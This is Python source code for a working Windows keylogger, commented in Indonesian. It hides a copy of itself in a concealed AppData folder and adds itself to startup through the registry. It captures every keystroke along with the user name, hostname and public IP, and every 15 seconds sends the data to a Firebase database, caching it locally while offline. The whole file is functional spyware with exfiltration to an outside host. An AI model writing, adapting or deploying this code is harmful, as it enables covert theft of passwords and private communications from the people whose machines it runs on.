import keyboard
import time
import threading
import os
import sys
import json
import getpass
import socket
import requests
import firebase_admin
from firebase_admin import credentials, db
import hashlib
import winreg
import shutil
from pathlib import Path

APP_NAME = "monsy"
HIDDEN_DIR = os.path.join(os.getenv("APPDATA"), "SystemFiles")
HIDDEN_EXE = os.path.join(HIDDEN_DIR, f"{APP_NAME}.exe")

def move_to_hidden_folder():
    if not os.path.exists(HIDDEN_DIR):
        os.makedirs(HIDDEN_DIR)
        # Tambahkan atribut hidden (khusus Windows)
        os.system(f'attrib +h "{HIDDEN_DIR}"')

    # Jika belum dijalankan dari lokasi tersembunyi
    current_path = os.path.abspath(sys.argv[0])
    if current_path != HIDDEN_EXE:
        try:
            shutil.copy2(current_path, HIDDEN_EXE)
            os.system(f'attrib +h "{HIDDEN_EXE}"')  # Sembunyikan file .exe
            os.startfile(HIDDEN_EXE)
            sys.exit()  # Keluar dari yang asli
        except Exception as e:
            print("Gagal memindahkan:", e)

def add_to_startup():
    try:
        key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_SET_VALUE) as key:
            winreg.SetValueEx(key, APP_NAME, 0, winreg.REG_SZ, HIDDEN_EXE)
    except Exception as e:
        print("Gagal menambahkan ke registry:", e)

def resource_path(relative_path):
    try:
        base_path = sys._MEIPASS
    except Exception:
        base_path = os.path.abspath(".")

    return os.path.join(base_path, relative_path)

# Firebase setup
cred_path = resource_path("credentials.json")
cred = credentials.Certificate(cred_path)
firebase_admin.initialize_app(cred, {
    'databaseURL': 'https://datakey-162f4-default-rtdb.asia-southeast1.firebasedatabase.app/'
})
ref = db.reference('keylogger')
user = getpass.getuser()
hostname = socket.gethostname()
try:
    ip = requests.get('https://api.ipify.org').text
except:
    ip = "Tidak tersedia"

buffer = []
lock = threading.Lock()

def key_event(e):
    with lock:
        buffer.append(f"{e.name} - ")

keyboard.on_press(key_event)

def is_connected():
    try:
        requests.get("https://www.google.com", timeout=5)
        return True
    except:
        return False

def simpan_lokal(data):
    try:
        with open("pending.jsonl", "a") as f:
            f.write(json.dumps(data) + "\n")
    except Exception as e:
        print("Gagal simpan lokal:", e)

def baca_lokal():
    if not os.path.exists("pending.jsonl"):
        return []
    try:
        with open("pending.jsonl", "r") as f:
            lines = f.readlines()
        os.remove("pending.jsonl")
        return [json.loads(line.strip()) for line in lines]
    except:
        return []

def upload_loop():
    while True:
        time.sleep(15)
        with lock:
            if not buffer:
                continue

            data = {
                'user': user,
                'hostname': hostname,
                'ip': ip,
                'timestamp': time.strftime("%Y-%m-%d %H:%M:%S"),
                'key': "".join(buffer)
            }

            if is_connected():
                try:
                    # kirim yang tersimpan dulu
                    for d in baca_lokal():
                        ref.push(d)

                    ref.push(data)
                    buffer.clear()
                except:
                    simpan_lokal(data)
                    buffer.clear()
            else:
                simpan_lokal(data)
                buffer.clear()

# Jalankan logika pemindahan & registry
move_to_hidden_folder()
add_to_startup()

threading.Thread(target=upload_loop, daemon=True).start()
print("Keylogger is running... Press 'Esc' to stop.")
keyboard.wait("esc")
